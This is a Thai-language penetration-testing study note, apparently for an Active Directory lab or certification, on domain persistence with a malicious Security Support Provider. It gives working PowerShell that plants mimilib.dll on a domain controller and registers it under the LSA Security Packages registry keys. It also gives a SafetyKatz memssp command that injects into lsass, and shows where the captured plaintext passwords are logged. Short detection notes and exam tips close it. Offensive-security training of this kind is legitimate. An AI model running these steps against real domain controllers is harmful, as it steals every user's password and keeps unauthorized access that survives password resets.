## 🎯 อยู่ที่ขั้นตอนไหน (Attack Phase)

- **Domain Persistence** — หลังได้ DA แล้ว ฝัง SSP ปลอมไว้บน DC เพื่อดักจับ credentials ทุก login ที่เกิดขึ้นในอนาคต

---

## 🔑 เงื่อนไขที่ต้องมี (Prerequisites)

- สิทธิ์ที่ต้องมี: **Domain Admin**
- เครื่องมือที่ต้องมี: **SafetyKatz.exe**, **mimilib.dll**
- ข้อมูลที่ต้องรู้ล่วงหน้า:
    - Path ของ DC (`dcorp-dc.dollarcorp.moneycorp.local`)
    - ต้องเข้าถึง `C:\Windows\system32` บน DC ได้

---

## ⚔️ คำสั่งโจมตี (Attack Command)

วิธีที่ 1: **วาง mimilib.dll + แก้ Registry** (Persistent ข้ามรีบูต)

```powershell
# Step 1: copy mimilib.dll ไปไว้ที่ system32 ของ DC
copy mimilib.dll \\dcorp-dc\C$\Windows\system32\

# Step 2: อ่านค่า Security Packages ปัจจุบัน
$packages = Get-ItemProperty `
HKLM:\SYSTEM\CurrentControlSet\Control\Lsa\OSConfig\ `
-Name 'Security Packages' | `
select -ExpandProperty 'Security Packages'

# Step 3: เพิ่ม mimilib เข้าไป
$packages += "mimilib"

# Step 4: เขียนค่ากลับเข้า Registry ทั้ง 2 ที่
Set-ItemProperty `
HKLM:\SYSTEM\CurrentControlSet\Control\Lsa\OSConfig\ `
-Name 'Security Packages' -Value $packages

Set-ItemProperty `
HKLM:\SYSTEM\CurrentControlSet\Control\Lsa\ `
-Name 'Security Packages' -Value $packages
```

วิธีที่ 2: **Inject เข้า lsass โดยตรง** (ไม่ต้องแตะ disk มาก แต่ไม่ persistent)

```powershell
# inject mimilib เข้า lsass memory โดยตรง
SafetyKatz.exe -Command '"misc::memssp"'

# ดู credentials ที่ดักได้
type C:\Windows\system32\mimilsa.log
```

---

## ✅ ผลลัพธ์ที่ได้ (What You Get)

- ทุก login ที่เกิดบน DC ถูกบันทึกเป็น **plaintext** ลงไฟล์
- ไฟล์อยู่ที่ `C:\Windows\system32\mimilsa.log`
- แม้ Blue Team เปลี่ยน password ใหม่ → login ครั้งถัดไปก็ถูกจดอีก 😈

---

## ➡️ ขั้นต่อไป (Next Step / Attack Path)

- รอ Admin มา login แล้วอ่าน `mimilsa.log` เก็บ credentials ใหม่
- ใช้ credentials ที่ได้ไปทำ **Lateral Movement** หรือ **DCSync** รอบใหม่

---

## 🛡️ ร่องรอยที่ทิ้งไว้ (Detection Notes)

- ไฟล์แปลกปลอม `mimilib.dll` อยู่ใน `C:\Windows\system32`
- Registry key `Security Packages` มีค่า `mimilib` เพิ่มเข้ามา
- Event **4657** — Registry ถูกแก้ไข
- ไฟล์ `mimilsa.log` ที่เก็บ plaintext credentials อยู่ใน system32

---

## 💡 จุดที่ต้องระวัง / คำถามที่ชอบออกสอบ

- วิธี inject เข้า lsass **ไม่ persistent** — รีบูต DC ปุ๊บหายทันที
- วิธี Registry **persistent ข้ามรีบูต** แต่ต้องวาง `mimilib.dll` ไว้ใน system32 ด้วย
- ใช้ได้ดีในองค์กรจริงที่มี admin login ตลอดเวลา แต่**แทบไม่มีประโยชน์ในแล็บ** เพราะไม่มีคนมา login จริงๆ
- Not stable บน **Server 2019 และ 2022** สำหรับวิธี inject